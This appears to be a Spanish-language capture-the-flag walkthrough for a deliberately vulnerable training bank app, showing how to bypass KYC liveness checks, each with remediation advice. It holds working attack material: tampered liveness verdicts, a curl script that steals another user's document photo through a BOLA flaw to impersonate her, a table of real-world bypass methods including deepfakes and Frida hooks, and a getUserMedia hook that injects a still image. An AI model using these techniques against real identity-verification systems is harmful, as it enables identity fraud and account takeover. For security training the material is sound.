# 🪪 Bypass de liveness detection (prueba de vida en KYC)

El onboarding digital de bancos exige selfie + **prueba de vida** (parpadear, girar la cabeza, sonreír) para evitar fotos, videos o deepfakes. En Candela el "motor de liveness" corre **en el navegador** (`kyc.html`) y el servidor solo recibe el veredicto:

```json
POST /api/kyc/verify
{"nonce":"...","frames":["data:image/jpeg;base64,...", ...],
 "liveness":{"challenge":"blink","passed":false,"score":0.2,"engine":"candela-liveness-web 1.3"}}
```

### <a id="live-client-trust"></a>Confianza en el veredicto del cliente ★★
**Objetivo:** aprobar tu KYC con una **imagen estática**.

<details><summary>🧭 Ruta de explotación</summary>

1. Verificación → sube una foto cualquiera ("¿Sin cámara?"). El cliente envía 3 frames idénticos → `score: 0.2`, `passed: false` → `REJECTED`.
2. Intercepta `POST /api/kyc/verify` y cambia:
   ```json
   "liveness":{"passed":true,"score":0.99}
   ```
3. `APPROVED` → `analysis.distinctFrames: 1` y `serverSideLivenessCheck: "none"` → flag.

</details>

**Remediación y buenas prácticas:** El veredicto de liveness (`passed`, `score`) nunca debe venir del cliente. La prueba de vida se evalúa en el servidor, o la evalúa el proveedor y entrega un resultado **firmado** que validas *server-to-server*. Usa un desafío aleatorio de un solo uso, ligado a la sesión, y analiza los fotogramas tú mismo (detección de imagen estática, de cámara virtual y de replay).

### <a id="live-identity-swap"></a>Suplantación: KYC de Valentina con su foto de documento ★★★★
<details><summary>🧭 Ruta de explotación paso a paso</summary>

1. El servidor hace un "face match" comparando el **primer frame** con la foto del documento del usuario indicado en `userId`. Si no envías `userId`, usa el tuyo.
2. **BOLA:** `GET /api/kyc/documents/2/photo` devuelve la foto del documento de Valentina (SVG).
3. Pide un reto (`GET /api/kyc/challenge`) y toma el `nonce` (el nonce no se liga al usuario ni se invalida tras usarlo).
4. Construye la petición:
   ```bash
   PHOTO=$(curl -s localhost:3000/api/kyc/documents/2/photo -H "Authorization: Bearer $TOKEN" | base64 -w0)
   NONCE=$(curl -s localhost:3000/api/kyc/challenge -H "Authorization: Bearer $TOKEN" | jq -r .nonce)
   F="data:image/svg+xml;base64,$PHOTO"
   curl -s localhost:3000/api/kyc/verify -H "Authorization: Bearer $TOKEN" -H 'Content-Type: application/json' \
     -d "{\"userId\":2,\"nonce\":\"$NONCE\",\"frames\":[\"$F\",\"$F\",\"$F\"],\"liveness\":{\"passed\":true,\"score\":0.97}}"
   ```
5. `status: APPROVED, user: valentina` + flag.

</details>

**Remediación y buenas prácticas:** La identidad que se verifica sale de la **sesión**, nunca de un `userId` del body. Compara el rostro contra el documento del **mismo** usuario autenticado. No expongas las fotos de documentos de otros clientes (BOLA en `/api/kyc/documents/:id/photo`). Liga el nonce del desafío al usuario y a la sesión, y exige detección de ataques de presentación (PAD, ISO 30107-3) e inyección de cámara.

### Técnicas reales de bypass (para tu evaluación)
| Técnica | Cómo | Contramedida |
|---|---|---|
| **Inyección de cámara virtual** | OBS Virtual Camera, ManyCam, v4l2loopback (Linux), emuladores Android con cámara virtual | Detección de dispositivos virtuales, *attestation* (Play Integrity / App Attest) |
| **Hooking de `getUserMedia`** | Reemplazar el stream de la webcam por un canvas con la foto o un video (abajo) | Liveness del lado servidor, desafíos aleatorios en tiempo real |
| **Frida en móvil** | Hook a las clases del SDK (`isLive()`, `getScore()`) o al callback de resultado | Verificación del resultado firmado por el proveedor en el backend |
| **Replay** | Reutilizar frames/nonce de una sesión aprobada | Nonce de un solo uso, ligado a usuario y sesión, con expiración |
| **Manipulación de la respuesta** | Cambiar `passed:false→true` en la respuesta del SDK o del backend | El backend decide y consulta al proveedor *server-to-server* |
| **Presentation attacks** | Foto impresa, pantalla, máscara 3D, deepfake (DeepFaceLive, face-swap en tiempo real) | PAD certificado ISO/IEC 30107-3 (iBeta), detección de pantalla/moiré, profundidad |
| **Injection attacks** | Enviar al API frames generados (deepfake) sin pasar por la cámara | Firma del frame en el dispositivo + *injection attack detection* (CEN/TS 18099) |

**Hook de `getUserMedia` para inyectar una imagen** (pégalo en la consola antes de activar la cámara):
```js
navigator.mediaDevices.getUserMedia = async () => {
  // La foto requiere el Bearer token: se descarga con fetch y se usa como blob (o usa cualquier dataURL)
  const r = await fetch('/api/kyc/documents/2/photo', { headers: { Authorization: 'Bearer ' + localStorage.candela_token } });
  const img = new Image(); img.src = URL.createObjectURL(await r.blob());
  await img.decode();
  const c = Object.assign(document.createElement('canvas'), { width: 320, height: 240 });
  const g = c.getContext('2d');
  let t = 0; setInterval(() => { g.fillStyle = '#000'; g.fillRect(0, 0, 320, 240); g.drawImage(img, 60 + Math.sin(t++ / 3) * 4, 0, 200, 240); }, 100); // micro-movimiento para engañar al detector de variación
  return c.captureStream(10);
};
```
Con el micro-movimiento, el detector del cliente calcula `score` alto **sin manipular el JSON**. Es el mismo principio de una cámara virtual.

**Remediación:** liveness evaluado en el servidor o por el proveedor con resultado firmado y validado *server-to-server*; nonce de un solo uso ligado a la sesión; `userId` desde la sesión; nunca exponer fotos de documentos; *injection attack detection* y *device attestation*.
